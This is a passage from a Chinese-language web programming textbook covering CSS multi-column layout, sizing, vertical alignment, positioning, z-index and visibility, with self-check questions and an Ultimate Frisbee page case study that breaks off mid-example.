需要注意的是，任何紧跟在这些列之后的内容都应该清除之前设置的浮动。如果不这样做，后续内容会尝试环绕浮动列流动，这通常会产生错误的外观。如果示例 4.28 的代码在最后一个段落上没有设置 clear 属性，它将呈现图 4.11 所示的外观。最后一个段落实际上出现在列 div 的左侧，这很可能不是预期的外观。有趣的是，段落的黄色背景也会渗透到 div 中。为了避免这种情况，我们可以显式地给列 div 设置 background-color 为白色。

![](img/b9238616310716971170a44e5b96fc70_135_1.png)

## 图 4.11 未设置 clear 的多列布局

有时你不需要对列之间的换行进行如此精细的控制，只希望一段文本流入多列中。对于这种情况，CSS3 添加了一组实用的属性，允许你为特定元素设置多列布局。

| CSS 属性 | 描述 | 值 |
|---|---|---|
| column-count | 要使用的列数 | 整数 |
| column-fill | 如何选择列的大小 | balance（默认值），auto |
| column-gap | 列之间的间距 | 大小（px、pt、%、em） |
| column-rule | 列之间的垂直线 | 宽度、样式和颜色（类似边框） |
| column-span | 允许元素跨越多列 | 1（默认值）或 all |
| column-width | 每列的宽度 | 大小（px、pt、%、em） |

示例 4.29 演示了一个基本的三列布局，列间距为 40px，列之间有虚线边框。浏览器决定在哪里分割列，而不是我们自己将 div 分割成更小的 div。

```html
<div id="columns">
Lorem ipsum dolor sit amet, consectetur adipisicing elit, sed do eiusmod
tempor incididunt ut labore et dolore magna aliqua. Ut enim ad minim
veniam, quis nostrud exercitation ullamco laboris nisi ut aliquip ex ea
commodo consequat. Duis aute irure dolor in reprehenderit in voluptate
velit esse cillum dolore eu fugiat nulla pariatur.
Excepteur sint occaecat cupidatat non proident, sunt in culpa qui officia
deserunt mollit anim id est laborum.
</div>
<p>I am the text that follows the columns. This is some really important
text. You should read it!</p>
```

```css
#columns {
  column-count: 3;
  column-gap: 40px;
  column-rule: 2px dotted gray;
}
```

Lorem ipsum dolor sit amet, consectetur adipisicing elit, sed do eiusmod tempor incididunt ut labore et dolore magna aliqua. Ut enim ad minim veniam, quis
nostrud exercitation ullamco laboris nisi ut aliquip ex ea commodo consequat. Duis aute irure dolor in reprehenderit in voluptate velit esse cillum dolore eu fugiat nulla
pariatur. Excepteur sint occaecat cupidatat non proident, sunt in culpa qui officia deserunt mollit anim id est laborum.

I am the text that follows the columns. This is some really important text. You should read it!

## 示例 4.29 多列布局（CSS3）

在本教材出版时，并非所有浏览器都支持各种列属性。如果在属性名称前加上连字符和代表浏览器渲染引擎的字符串，一些浏览器会为实验性的新 CSS 功能提供临时支持。两种常见的前缀是 -moz（用于 Mozilla Firefox）和 -webkit（用于 Google Chrome 和 Apple Safari，它们使用名为“WebKit”的通用网页渲染引擎）。例如，此刻 Firefox 不识别 column-count 属性，但如果你将属性名改为 -moz-column-count，它将完美工作。同样，Chrome 和 Safari 会响应 -webkit-column-count 这个名称。想要立即使用这些新功能的 Web 开发者通常会在 CSS 文件中包含所有三个版本。他们会在前面的示例中将 column-count、-moz-column-count 和 -webkit-column-count 都设置为 3。（许多开发者最初也对 border-radius 做了同样的处理，但该属性现在获得了更好的支持。）

其意图是，一旦浏览器完全可靠地支持这些属性，这些带连字符前缀的版本将变得不再必要，可以使用属性名的普通版本。希望当你阅读本文时，所有浏览器都能正确支持列属性，而无需任何前缀技巧。

## 自检

- 7. 设置 float: right; 和 text-align: right; 有什么区别？
- 8. 如果将两个连续元素浮动到页面的同一侧，会发生什么？这两个元素相互之间会出现在哪里？
- 9. 为什么给浮动元素设置宽度很重要？如果不设置会发生什么？
- 10. overflow 属性的含义是什么？它与浮动元素有何关系？
- 11. 鉴于以下代码（已缩写）：

```html
<div id="main">
<h1>My fan site</h1>
<img src="images/starhome.png" alt="starhome" />
<p>Starhome Sprinter is a Flash animated Internet cartoon...</p>
<p>Most of the site's traffic comes from the United States...</p>
<p>The cartoons are nominally centered on title character ...</p>
<p>Starhome's theme song says, "Everyperson! Everyperson!"</p>
</div>
```

要使页面呈现以下外观，需要什么 CSS 代码？

![](img/b9238616310716971170a44e5b96fc70_137_0.png)

## 4.4 大小和定位

我们已经看到，每个元素都有默认位置和大小。块级元素的默认位置是沿页面垂直堆叠。内联元素的默认位置是在其包含块级元素内从上到下按从左到右的流排列。块级元素的默认宽度是页面宽度的 100%，默认高度是其内联内容的高度。内联元素的默认大小仅足以容纳其内容。可以使用本节所示的 CSS 属性更改这些默认值。

### 4.4.1 宽度和高度

| 属性 | 含义 |
| :--- | :--- |
| width, height | 元素内容区域的宽度或高度 |
| max-width, max-height, min-width, min-height | 此元素的最小或最大尺寸 |

可以通过设置元素的 CSS width 和 height 属性来更改其内容的大小。在讨论浮动元素时，我们已经提到过 width 属性。为元素指定最小和最大尺寸也是合法的。当设置最小或最大值时，浏览器会尝试使用元素的默认尺寸，但如果该尺寸会超过最小值或最大值，则尺寸会被限制在该边界内。上述所有属性仅适用于块级元素和 img 元素；对于其他内联元素（除非它们是浮动的）则被忽略。

示例 4.30 演示了多个元素的大小调整。请注意，由于 h2 被赋予了 3em 的高度，其框现在对于其内容来说太高了，因此标题内的文本出现在元素顶部，下方有一些空的阴影区域。本章后面我们将看到，如果需要，可以如何使用 vertical-align 属性来更改这一点。

```html
<p>This is a paragraph with a fair amount of text.</p>
<h2>This is an h2</h2>
```

```css
p {
  width: 10em;
  background-color: yellow;
  border: 2px solid black;
}

h2 {
  height: 3em;
  background-color: aqua;
  border: 2px solid black;
}
```

![](img/b9238616310716971170a44e5b96fc70_138_0.png)

示例 4.30 宽度和高度

### 居中块级元素

也可以使用边距将块级元素在页面上居中。为此，给元素设置一个宽度，然后将其 margin-left 和 margin-right 设置为特殊值 auto。auto 值的意思是让浏览器决定边距。在这种情况下，将两者都设置为 auto 的效果是使它们大小相同，从而将元素水平放置在页面中央。示例 4.31 说明了这种技术。

```html
<p>
Lorem ipsum dolor sit amet, consectetur adipisicing elit,
sed do eiusmod tempor incididunt ut labore et dolore magna aliqua.
</p>

p {
border: 2px solid black;
margin-left: auto;
margin-right: auto;
width: 33%;
}
```

![](img/b9238616310716971170a44e5b96fc70_139_0.png)

### 示例 4.31 使用 auto 边距居中

使用 auto 边距居中只有在元素有宽度设置时才有效；如果没有，元素将占据页面宽度的 100%，太宽而无法居中。

理解将块级元素居中与居中其中的内联内容之间的区别很重要。请注意，前面示例中的文本不是居中对齐的；每一行都是左对齐的，只是不相对于页面的左边缘。要在块级元素内居中内联文本，请给块级元素设置 text-align: center; 而不是。

### 内联元素

你也可以调整内联元素的大小和位置，尽管它们与块级元素之间存在一些区别：

- 各种大小属性（width、height、min-width、max-height 等）对于内联框被忽略，除非与 img 元素一起使用。
- margin-top 和 margin-bottom 属性被忽略。（margin-left 和 margin-right 可以工作。）
- padding-top 和 padding-bottom 属性会按预期在内联元素及其边框之间产生填充，但它们不会导致相邻行间距更大。这可能导致内联元素的边框或填充溢出到上下行中。img 元素是这一规则的唯一例外；带有垂直填充的 img 元素会在自身与相邻行之间造成间距。（padding-left 和 padding-right 属性在内联元素上的行为符合预期；它们会导致相邻文本内容向左和向右间距更大。）
- 包含块级元素的 text-align 属性控制其内部内联框的水平位置。





每个内联框的 vertical-align 属性在其块框内垂直对齐它。

vertical-align 属性是我们尚未讨论过的一个新属性，它有一些细微之处，因此值得单独成节。

## 垂直对齐

| 属性 | 含义 | 值 |
| :--- | :--- | :--- |
| vertical-align | 内联元素的垂直对齐 | baseline（默认）、top、middle、bottom、sub、super、text-top、text-bottom，或尺寸值或百分比 |

vertical-align 属性指定内联元素应在其块元素框内同一行的其他内容相对位置进行垂直对齐。默认值 baseline 使内容与内联文本中非悬垂字母的底部或基线垂直对齐。（悬垂字母是指 g 或 j 等具有部分字符伸出文本正常底线的字母。）

![](img/b9238616310716971170a44e5b96fc70_140_0.png)

示例 4.32 展示了几个具有不同垂直对齐方式的图像，以及它们相对于邻近文本的显示效果。段落的内联内容被包装在一个带有 inlinestyles 类的整体 span 中，以便我们可以为其应用边框，帮助你查看图像的相对垂直对齐。

```
<p>
<span class="inlinestyles">
Don't be sad! Turn that frown
<img src="Images/sad.png" alt="sad" /> upside down!
<img class="happy" src="images/smiley.png" alt="smile" />
Smiling burns calories, you know.
<img class="puppy" src="images/puppy.jpg" alt="puppy" />
Anyway, look at this cute puppy; isn't he adorable! So cheer up,
and have a nice day. The End.
</span>
</p>
```

```
p {
    border: 3px dashed black;
}
.inlinestyles {
    border: 3px solid red;
    vertical-align: bottom;
}
.happy {
    vertical-align: top;
}
.puppy {
    vertical-align: middle;
}
```

![](img/b9238616310716971170a44e5b96fc70_141_0.png)

## 示例 4.32 垂直对齐

## 常见错误

有些情况下，你希望块元素内的图像高度与图像本身完全一致。（当你将图像放入表格时经常会遇到这种情况。我们将在后续章节讨论表格。）你可能会认为，通过将块元素的内边距设置为 0em 来使其大小正好适配图像应该可行。但当你这样做时，图像下方会留有一点空间，如示例 4.33 所示。

```
<p class="alert">
    <img src="images/smiley.png" alt="smile" />
</p>
```

```
.alert {
    background-color: red;
    margin: 0px;
    padding: 0px;
}
```

![](img/b9238616310716971170a44e5b96fc70_141_1.png)

## 示例 4.33 常见错误：图像下方的空间

尽管内边距和外边距均为 0，图像下方仍有红色空间。这是因为图像垂直对齐到段落的基线，而基线与底部不同。如示例 4.34 所示，将 `vertical-align` 设置为 `bottom` 可修复此问题，因为它会使图像也占据先前为空的基线区域。

```
<p class="alert">
  <img class="bottom" src="images/smiley.png" alt="smile" />
</p>
.alert {
  background-color: red;
  margin: 0px;
  padding: 0px;
}
.bottom {
  vertical-align: bottom;
}
```

![](img/b9238616310716971170a44e5b96fc70_142_0.png)

## 示例 4.34 修复图像下方空间的错误

请注意，现在图像与包含它的区域的顶部和底部齐平，下方不再显示红色空间。修复此问题的另一种方法是将 `line-height` 属性设置为 `0px`，这会将基线置于与底部相同的位置，但这种方法更 hacky。

## 4.4.2 定位

| 属性 | 含义 | 值 |
| :--- | :--- | :--- |
| position | 元素在页面上的位置 | static：默认位置<br>relative：相对于其正常静态位置的偏移<br>absolute：在其包含元素内的特定偏移处<br>fixed：在浏览器窗口内的固定位置 |
| top, bottom, left, right | 元素边缘的偏移 | px、pt、em 或 % 单位的尺寸 |

有时，页面内容的标准流并不适合展示页面信息。例如，你的页面可能有一个侧边栏链接，你希望用户向下滚动页面后它始终可见。或者，你可能有一对块元素，希望它们水平并排显示。为了实现这些效果，我们可以使用强大的 CSS `position` 属性，它从多个定位模型中选择来定位元素。

### 相对定位

将元素的位置设置为相对于其正常静态位置的偏移。

默认位置是 static，表示将元素放置在正常文档流中。但我们可以用多种方式将元素从正常流中提取出来。示例 4.35 演示了 *相对定位*，它允许你将元素的位置相对于其正常静态位置稍微偏移。

```
<p>
This example has <span id="lifted">some text</span>
</p>
```

```
#lifted {
position: relative;
left: 0.5em;
top: 1em;
border: 2px solid black;
}
```

此示例带有相对位置的 [box]。

### 示例 4.35 相对定位

在元素上将 position 设置为 relative 后，你可以设置其 top、bottom、left 或 right 属性，以指定元素框相应边缘的相对调整。

### 绝对定位

将元素的位置设置为相对于其包含块元素的偏移。

position 为 *absolute* 的元素在页面上被赋予 *绝对位置*，并从正常流中移除。它们相对于包含它们的块元素进行偏移定位，前提是该块也使用 *absolute* 或 *relative* 定位。（如果不是，则位置相对于整个网页的边缘。）

页面上的其他元素在自行布局时会完全忽略绝对定位的元素。就它们的布局和定位而言，仿佛该元素根本不存在。示例 4.36 演示了绝对定位，图 4.13 显示了外观。

```
<div id="area1">...</div>
<div id="area2">
...
<div id="menubar">...</div>
</div>
<p>...</p>
```

```
#menubar {
position: absolute;
top: 20px;
right: 40px;
width: 100px;
}
```

### 示例 4.36 绝对定位

![](img/b9238616310716971170a44e5b96fc70_144_0.png)

与相对定位一样，元素的位置由其 top、bottom、left 和 right 属性的值决定。你通常还应指定 width 属性。

通常，绝对定位元素的坐标相对于整个页面。如果你希望它们相对于页面上的某个特定元素，请将绝对定位的元素包裹在使用 absolute 或 relative 定位的另一个元素内。一种常见做法是使用一个设置了 relative 定位但未指定 left、top、right 或 bottom 值的外部 div。这会使外部 div 保持在其正常静态位置，同时也作为内部任何绝对定位元素的参考点。示例 4.37 演示了这种技术。

```
<div id="area1">...</div>
<div id="area2">
<div id="menubar">...</div>
</div>
<p>...</p>
```

```
#area2 { /* menubar will be relative to this div's position */
    position: relative;
}
#menubar {
    position: absolute;
    top: 20px;
    right: 40px;
    width: 100px;
}
```

### 示例 4.37 带有相对包含元素的绝对定位

![](img/b9238616310716971170a44e5b96fc70_145_0.png)

图 4.14 带有相对包含元素的绝对定位（输出）

如果你对绝对位置使用百分比，除非如示例 4.38 所示将 body 样式设置为 100% 的宽度/高度，否则在某些浏览器中可能看不到正确的布局。

```
body {
    width: 100%;
    height: 100%;
}
#menubar {
    position: absolute;
    top: 20px;
    right: 40px;
    width: 20%;
    height: 50%;
}
```

### 示例 4.38 Body 宽度和高度样式

绝对定位听起来很像浮动元素。但一个关键区别是，与绝对定位元素不同，浮动元素仍会影响附近内联内容的流动。浮动元素从文档的正常块流中移除，块元素在其下方自行布局，在布局时忽略它。但这些块元素内的内联内容确实会尊重浮动元素并整齐地环绕它。绝对定位元素在布局期间会被页面上的其他元素忽略。

### 固定定位

将元素的位置设置为浏览器屏幕上的绝对位置。

position 值为 fixed 的元素在屏幕上被赋予固定位置，并从正常流中移除。这与绝对定位非常相似，区别在于 fixed 元素相对于整个浏览器窗口定位，而不是相对于页面或其包含元素。换句话说，fixed 元素将始终停留在屏幕上的同一位置，即使用户在页面上向上或向下滚动。固定定位适用于你希望始终在页面上可见的内容，例如链接侧边栏（shudder）或广告。

示例 4.39 中的 CSS 代码与之前看到的示例 4.36 相同，只是使用 fixed 而不是 absolute 定位。图 4.15 中的屏幕图显示了用户之后的页面


已向下滚动。页面的菜单栏部分保持在原位，不会随其下方的其他页面内容一起滚动。

```html
<div id="area1">...</div>
<div id="area2">
<div id="menubar">...</div>
</div>
<p>...</p>
```

```css
#menubar {
position: fixed;
top: 20px;
right: 40px;
width: 100px;
}
```

### 示例 4.39 固定定位

![](img/b9238616310716971170a44e5b96fc70_146_0.png)

图 4.15 固定定位（输出，向下滚动页面后）

left、right、top 或 bottom 值可以为负数，从而使元素位于可见浏览器窗口之外。这可以产生一种不错的“悬挂”效果，即元素部分超出页面。示例 4.40 显示了所需的 CSS，图 4.16 显示了结果外观的图示。

```css
#menubar {
position: fixed;
top: 20px;
left: -50px;
width: 100px;
}
```

### 示例 4.40 带负偏移量的固定位置

![](img/b9238616310716971170a44e5b96fc70_147_0.png)

图 4.16 带负偏移量的固定位置（输出）

## 4.4.3 Z索引

| 属性 | 含义 | 值 |
|---|---|---|
| z-index | 元素的三维排列顺序 | auto（默认），或一个整数 |

z-index 属性设置哪个绝对定位或固定定位的元素会出现在占据相同空间的另一个元素之上。z-index 值较大的元素会出现在屏幕同一部分的任何其他元素之上。

## 4.4.4 元素可见性

| 属性 | 含义 | 值 |
|---|---|---|
| display | 元素是显示为块级元素、内联元素，还是根本不显示 | block（显示为块级元素），inline（显示为内联元素），none（不显示此元素），... |
| visibility | 元素的内容是否可以在页面上看到 | visible（默认），或 hidden |
| opacity | 元素透明度 | 0.0（透明）到 1.0（不透明）之间的实数 |

CSS 具有名为 display 和 visibility 的属性，可让你在页面上隐藏元素。这两个属性之间有一些区别，我们将在以下各节中讨论。CSS3 还通过新的 opacity 属性添加了部分透明度效果。

### display 属性

display 属性设置浏览器应使用哪种 CSS 框来显示特定元素。这是一个强大的属性，让你可以在 HTML 上“扮演上帝”一下。例如，你可以将 li 设置为显示为内联元素，尽管浏览器通常会将其显示为块级元素。示例 4.41 演示了显示为内联元素的标题。

```html
<h2>This is a heading</h2>
<h2>This is another heading</h2>
```

```css
h2 {
 background-color: yellow;
 border: 1px solid black;
 display: inline;
 }
```

![](img/b9238616310716971170a44e5b96fc70_148_0.png)

### 示例 4.41 将块级元素显示为内联元素

设置 display 属性不会影响什么是有效的 HTML。例如，即使将 span 的 display 设置为 block，如果 span 未放置在块级元素内，W3C HTML 验证器也会报错。谨慎使用 display，因为它可能会彻底改变页面布局。

display 的一个常见用途是使列表内容水平显示而不是垂直显示。大多数新手 Web 开发者认为 ul 在页面上显示为带项目符号的列表，每个项目占一行。但通过将列表项设置为 display inline，列表会水平流动，每个项目旁边没有项目符号。示例 4.42 说明了这种技术。

```html
<ul id="menubar">
 <li>News</li>
 <li>Links</li>
 <li>Members Only</li>
 <li>Join</li>
</ul>
```

```css
li {
 display: inline;
 padding: 0.5em;
 border: 2px solid gray;
 }
```

![](img/b9238616310716971170a44e5b96fc70_148_1.png)

### 示例 4.42 将列表显示为内联元素

你可能会问，为什么在示例 4.42 中使用无序列表，而不是，比如说，一个包含四个 span 元素的段落来作为列表项。但请记住，我们应该根据内容的含义来选择 HTML 标签。上述部分标题是一个列表，而不是一个段落。将它们标记为列表项，比简单地将它们标记为文本跨度在语义上更具描述性。

display 还可以有其他值，（例如 compact 和 table-column-group），但其中大多数是涉及表格的晦涩值，我们将在本教程后面介绍。

display 设置为 none 的元素在页面上根本不会显示。例如，示例 4.43 中的代码在浏览器中不会产生任何可见输出。目前，将 display 设置为 none 而不是直接从页面源代码中删除元素或将其注释掉可能说不通。但在后面的章节中，我们将看到 display 的一个常见用法，即使用 JavaScript 响应用户事件动态显示和隐藏元素。

```html
<div class="secret">No one will be able to see this! :-(</p>
<p>But you can see this</p>
</div>
```

```css
p.secret {
  display: none;
}
```

![](img/b9238616310716971170a44e5b96fc70_149_0.png)

### 示例 4.43 未显示的元素

### visibility 属性

visibility 属性设置元素是否应在屏幕上显示。元素的默认可见性为 visible，但当元素的 visibility 设置为 hidden 时，元素不会在页面上显示。display 和 visibility 属性之间的主要区别如下：

- display: none; 表示元素不占用页面空间（“它不在那里”）
- visibility: hidden; 表示元素仍占用页面空间，但其内容未被绘制且对用户不可见（“它在那里，但我看不见它”）

示例 4.44 显示了一个隐藏的元素。这不太有趣，因为你看不到该元素。但请注意，包含隐藏段落的区域足够大，可以容纳该段落，这与之前将 display 设置为 none 的示例不同，在之前的示例中，外部区域更小。

```html
<div class="secret">No one will be able to see this! :-(</p>
<p>But you can see this</p>
</div>
```

```css
p.secret {
  visibility: hidden;
}
```

![](img/b9238616310716971170a44e5b96fc70_149_1.png)

### 示例 4.44 隐藏的元素

稍后我们将使用此属性在响应 JavaScript 中的用户事件时显示和隐藏页面上的动态 HTML 内容。在某些情况下，将 visibility 设置为 hidden 比将 display 设置为 none 更好，因为页面布局已经为隐藏元素分配了空间，因此当我们指示元素出现时，布局不会改变。

### opacity 属性

opacity 属性设置元素在不透明（实心且可见）与透明（不可见；能够看穿）之间具有某一程度的可见性。将 opacity 设置为 1.0 会使元素完全可见，仿佛未设置任何值。将其设置为 0.0 会使元素不可见，仿佛设置了 visibility: hidden;。（元素仍占用页面空间，这与 display: none; 不同。）更有趣的值介于 0.0 和 1.0 之间，此时元素部分可见且部分透明，让你能隐约看到其下方的内容。示例 4.45 显示了一组具有不同透明度的图像；注意背景中的对角线如何逐渐开始显示在 Starhome Sprinter 图像中。

```html
<img id="pic1" src="starhome.png" alt="icon" />
<img id="pic2" src="starhome.png" alt="icon" />
<img id="pic3" src="starhome.png" alt="icon" />
<img id="pic4" src="starhome.png" alt="icon" />
<img id="pic5" src="starhome.png" alt="icon" />
<img id="pic6" src="starhome.png" alt="icon" />
```

```css
body { background-image: url(diagonal-lines.jpg); }
#pic1 { opacity: 1.0; } /* fully opaque */
#pic2 { opacity: 0.8; }
#pic3 { opacity: 0.6; }
#pic4 { opacity: 0.4; }
#pic5 { opacity: 0.2; }
#pic6 { opacity: 0.0; } /* fully transparent */
```

![](img/b9238616310716971170a44e5b96fc70_150_0.png)

示例 4.45 使用 opacity 属性的部分透明元素

## 自我检查

- 12. 什么 CSS 代码可以将段落在页面上水平居中，使其占据页面宽度的一半，并且段落内的文本右对齐？

- 13. 什么 CSS 代码可以将段落放在页面右侧边缘，使其占据页面宽度的一半，但段落内的文本左对齐？

- 14. 以下哪些 CSS 属性在设置于内联元素时会产生效果？全选。
  - a) margin
  - b) margin-top
  - c) margin-left
  - d) width
  - e) height
  - f) padding
  - g) padding-bottom
  - h) padding-right

- 15. 以下每个图像具有什么 vertical-align 值？





![](img/b9238616310716971170a44e5b96fc70_151_0.png)

我很好

- 16. 绝对定位和固定定位有什么区别？对于页面上可能想要放置的以下每个项目，哪种更合适？
- a) 一条应始终在页面上可见的链接栏
- b) 页面布局左侧显示各种新闻和更新的列；更新内容可能比浏览器窗口高度更长
- c) 想要让其出现在段落中某些文本右侧的图像
- d) 显示在正常页面内容之上且无法通过向下滚动浏览器窗口来躲避的弹出式广告

- 17. 在元素上设置 `display: none;` 和 `visibility: hidden;` 有什么区别？如何通过查看页面来区分它们？

## 4.5 案例研究：终极飞盘

作为本案例研究，让我们为与朋友组建的终极飞盘俱乐部制作一个网站，包含比赛公告、新闻文章以及其他飞盘网站的链接。我们在布局章节开始思考这个示例，但现在将创建并设计完整页面的样式。

页面顶部有一个标题。公告将在页面中央向下滚动，每个公告都带有一个带样式的子标题。某些公告包含图像，我们希望它们悬浮在文本右侧。新闻故事放在页面左侧的框中，嵌套在页面主部分内。右侧显示一个事件日历。由于日历和事件很重要，我们希望即使用户向下滚动页面，该部分也始终可见。当用户滚动页面时，事件日历不应移动。页面的期望外观如图 4.1 所示。

![](img/b9238616310716971170a44e5b96fc70_152_0.png)

图 4.17 终极飞盘网页，期望外观

如布局章节中所讨论，绘制页面各部分的粗略草图可能很有帮助。图 4.2 展示了我们想要创建的页面主要部分的粗略草图。

![](img/b9238616310716971170a44e5b96fc70_152_1.png)

图 4.18 飞盘页面布局部分（粗略草图）

为了实现期望的布局，我们需要将页面内容分组为各个部分，并为每个部分应用样式。在我们的页面中，这些部分包括中央主公告、左侧新闻项目和右侧日历。凭借我们新获得的 CSS id 和类、div 和 span、盒模型以及布局知识，我们可以实现期望的布局。

让我们假设我们从示例 4.46（缩写版）中显示的 HTML 代码开始，并且在设计页面样式的过程中希望尽可能少地更改 HTML 代码。

```html
<!DOCTYPE html>
<html>
<head><title>Ultimate Frisbee</title></head>
<body>
<h1>News</h1>
<ul>
<li>Ultimate frisbee declared an Olympic sport</li>
...
</ul>
<h1>Marty's Ultimate Page</h1>
<p>Welcome to my ultimate page!...</p>
<h2>2008 College and HS Westerns</h2>
<p><img src="ultimate.jpg" alt="ultimate" />
College Championships will be in Boulder, CO ...</p>
...
<h1>Events</h1>
<ul>
<li><a href="...">January</a></li>
<li><a href="...">February</a></li> ...
</ul>
</body>
</html>
```

### 示例 4.46 终极飞盘页面的初始 HTML 代码

让我们想出一个逐步解决这个问题的策略。以下操作顺序应该能帮助我们创建期望的页面外观：

- 1. 查看期望外观图片，确定页面的主要部分。更改 HTML 代码，以语义方式将这些部分表示为 div 元素。
- 2. 将页面链接到我们将逐步创建的 CSS 文件。
- 3. 添加与棘手布局无关的一般样式，例如字体、颜色和对齐方式。
- 4. 处理每个部分的布局，先从事件日历开始，然后是新闻部分和中央公告。

## 4.5.1 页面部分和一般样式

首先，让我们标记页面的主要部分，并根据需要将它们包装在 div 中。左侧的新闻和右侧的日历似乎是主要页面部分，因此它们各自都应该有一个 div。我们还要在包含公告的中央部分放置一个 div。我们将为每个部分分配一个 id 以便设置样式，如示例 4.47 所示。

```html
<div id="news">
<h1>News</h1>
<ul>
<li>Ultimate frisbee declared an Olympic sport</li> ...
</ul>
</div>

<div id="announcements">
<h1>Marty's Ultimate Page</h1> ...
</div>

<div id="calendar">
<h1>Events</h1>
<ul><li><a href="...">January</a></li> ...
</ul>
</div>
```

### 示例 4.47 终极飞盘页面部分

现在，让我们先尝试编写一些初始样式，暂时不必担心页面的复杂布局。我们将编辑 HTML 页面的头部，以包含指向我们 CSS 文件的链接：

```html
<head>
<link href="ultimate.css" type="text/css" rel="stylesheet" />
```

### 一般样式

整个页面主体应使用 12pt Tahoma 无衬线字体。中央公告部分具有绿色背景和黑色边框。页面上的 1 级标题应居中并减小边距。还要注意，2 级标题具有蓝色背景和白色文本，且其第一个单词使用大号字体。本章前面我们讨论了如何通过将文本包装在 span 中来实现此类样式。所有这些初始样式均显示在示例 4.48 中。

```css
body {
    font: 12pt "Tahoma", "Arial", sans-serif;
}
.announcement { /* text inside h2 headings */
    background-color: #0000cc;
    color: white;
}
#announcements {
    background-color: #ddffdd;
    border: 2px solid black;
}
.firstword {
    font-size: 32pt;
}
h1 {
    margin: 0em 0em 0.5em 0em;
    text-align: center;
}
```

### 示例 4.48 初始页面样式

## 4.5.2 图像、标题和列表样式

某些公告有关联的图像，这些图像应悬浮在主窗格右侧。与其为每个图像使用 CSS 类来设置样式，不如使用上下文选择器使公告区域内的所有 img 元素浮动。（我们将为每个公告的 h2 元素设置 clear 属性，以便一个公告的图像永远不会延伸到下一个公告。）示例 4.49 显示了相关的 CSS 样式。

```css
#announcements img {
  float: right;
  margin-left: 2em;
}
```

```css
#announcements h2 {
  border-bottom: 2px solid black;
  clear: right;
}
```

### 示例 4.49 标题和浮动图像的样式

日历和新闻部分有几种非布局样式，我们现在可以应用。新闻区域应使用较小的字体。此外，您会注意到，在我们的页面中，新闻项目列表是一个带项目符号的列表，而在期望的页面外观中，每个新闻项目周围没有项目符号和框。这可能会让您认为 ul 不是此项目列表的正确标签，但那是错误的逻辑。我们不是根据内容的外观来选择 HTML 标签；我们是根据内容的含义和语义来选择它们。这仍然是一个项目列表，因此 ul 是正确的标签。我们只需通过在新闻区域的列表上设置 list-style-type 属性来删除项目符号。为了实现这一点，我们不需要为列表分配 id；可以使用 CSS 上下文选择器来匹配 #news 区域内的任何 ul。此列表中的列表项本身（li）可以添加边框和背景颜色，以使其符合期望的外观。示例 4.51 显示了这些样式。

```css
#calendar {
  background-color: #00eeee;
  border: 2px solid black;
  line-height: 1.5em;
}
```

```css
#news { font-size: smaller; }
```

```css
#news > ul {
  list-style-type: none;
  padding-left: 0em;
}
```

```css
#news li {
  background-color: #ffffcc;
  border: 3px solid #ffff88;
  margin-bottom: 1em;
  padding: 1em;
}
```

### 示例 4.50 新闻和日历区域样式

应用所有前面的样式后，页面将如图 4.19 所示，作为分割截图显示页面顶部和底部的部分。




### 新闻
极限飞盘被宣布为奥运会项目
乔治·W·布什被飞盘击中，受伤

### Marty 的终极页面
欢迎来到我的终极页面！这里有新闻、链接以及与美国最被低估的运动相关的其他信息。

### 2008 年大学和高中西部赛

### 大学组
锦标赛将于 2008 年 5 月 16 日至 18 日在科罗拉多州博尔德举行。该活动将比往常早一周，并将与大学体育电视台（CSTV）的大学全国赛事联合举办。UPA 正与 CSTV 和草根极限飞盘合作举办此次活动。

高中西部赛至少相对来说将向东移动，到密苏里州独立城。如有兴趣索取申请表，请联系马修·伯曼 (mathew@newmoon.upa.org)。

### 赛事
- 一月
- 二月
- 三月
- 四月

![](img/b9238616310716971170a44e5b96fc70_156_0.png)

图 4.19 极限飞盘页面外观，第 1 版

## 4.5.3 页面布局

现在我们来做一些布局工作。右侧的日历即使在用户向下滚动页面后，也应保持在页面上的相同位置。为此，我们将日历区域设置为靠近页面右上角边缘的固定位置。我们将其宽度设置为 8em，正好适合其文本的宽度。

```css
#calendar {
	background-color: #00eeee;
	border: 2px solid black;
	line-height: 1.5em;
	position: fixed;
	right: 1em;
	top: 1em;
	width: 8em;
}
```

示例 4.51 日历区域样式

应用这些新样式后，页面呈现如图 4.20 所示。它仍然有几个明显的缺陷。首先，公告区域太宽，延伸到了固定的赛事日历下方。其次，新闻部分仍然位于页面顶部，而不是应该在的左侧。我们需要创建更多样式来修复这些问题。

![](img/b9238616310716971170a44e5b96fc70_157_0.png)

图 4.20 极限飞盘页面外观，第 2 版

首先让我们修复公告区域，使其不延伸到赛事日历下方。由于日历区域宽 8em，且距离页面右边缘 1em，我们可以为公告区域设置 10em 的右外边距，从而避免碰撞。

```css
#announcements {
background-color: #ddffdd;
border: 2px solid black;
margin-right: 10em;
}
```

左侧的新闻栏稍微棘手一些。它应该随页面滚动而移动，并且也应包含在中央公告区域内，公告文字围绕它环绕。这是使用浮动布局的理想情况。

```css
#news {
float: left;
}
```

但是，如果我们只设置浮动样式，外观仍然不太理想。我们会得到如图 4.21 所示的外观，新闻条目尴尬地插入到主公告区域中。这就是为什么对任何浮动内容始终设置宽度非常重要，以防止其变宽并干扰页面上的其他内容。

![](img/b9238616310716971170a44e5b96fc70_157_1.png)

图 4.21 极限飞盘页面外观，第 3 版

### 新闻和公告部分布局

让我们为新闻部分应用一些额外样式来清理它。它应该像赛事日历一样宽 8em。我们还可以在其四周各设置 1em 的外边距，以与相邻内容保持距离。

```css
#news {
 float: left;
 font-size: smaller;
 margin-left: 1em;
 width: 8em;
}
```

这些更改后，我们有了如下布局，如图 4.22 分两部分显示，以便您可以看到新闻区域的顶部和底部。外观与我们想要的非常接近，但新闻区域后面的文本向左移动得太远了。我们希望文本始终保持在新闻部分的右侧，贯穿整个页面。此外，新闻部分和公告文本之间没有间距，二级标题后面的黑色边框向左延伸到了新闻下方。

![](img/b9238616310716971170a44e5b96fc70_158_0.png)

图 4.22 极限飞盘页面外观，第 4 版

回想一下我们用来将公告部分与赛事部分分开的右外边距，我们可以尝试在公告部分设置类似的左外边距，以使其与浮动的新闻区域保持距离。这有所帮助，但会导致绿色背景和边框远离新闻部分，使其与所需的外观不同，如图 4.23 所示。

![](img/b9238616310716971170a44e5b96fc70_158_1.png)

图 4.23 极限飞盘页面外观，第 5 版

我们希望在公告区域设置左外边距，但不包括整个绿色框和边框。如何做到这一点？解决方案是添加一个额外的外层 div 来表示绿色背景和黑色边框，并将新闻和公告两部分都放在其中。然后我们可以在公告部分设置外边距，而不会移动边框或背景。

```html
<body>
<div id="main">
<div id="news">
<h1>News</h1> ...
</div>

<div id="announcements">
